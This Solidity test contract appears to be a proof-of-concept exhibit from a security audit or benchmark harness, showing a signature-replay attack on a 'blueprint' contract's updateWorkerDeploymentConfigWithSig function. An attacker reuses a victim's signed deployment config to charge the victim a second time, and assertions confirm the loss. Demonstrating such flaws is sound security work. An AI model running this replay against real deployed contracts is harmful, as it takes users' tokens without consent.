// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_456_L06_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    bytes32 internal project1;
    bytes32 internal project2;
    bytes32 internal req1;
    bytes32 internal req2;

    uint256 internal constant VICTIM_PK = 0xA11CE;
    string internal constant CONFIG = "config1";
    string internal constant SERVER = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBEEF);

        _setup();
        _createRequests();
        _register();

        bytes32 digest = blueprint.getRequestDeploymentDigest(project1, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), project1, req1, CONFIG, sig
        );
        uint256 afterLegit = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), project1, req2, CONFIG, sig
        );
        uint256 afterReplay = mockToken.balanceOf(victim);

        assertEq(afterLegit - afterReplay, 100e18, "replay did not charge victim");
        assertEq(mockToken.balanceOf(victim), 800e18, "victim should lose 200e18");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequests() private {
        project1 = keccak256("project1");
        project2 = keccak256("project2");

        vm.prank(victim);
        req1 = blueprint.createAgentWithToken(
            project1, "proposal1", dummyAddress, "server1", address(mockToken)
        );
        vm.prank(victim);
        req2 = blueprint.createAgentWithToken(
            project2, "proposal2", dummyAddress, "server2", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(project1, req1);
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(project2, req2);
    }

    function _register() private {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
    }
}
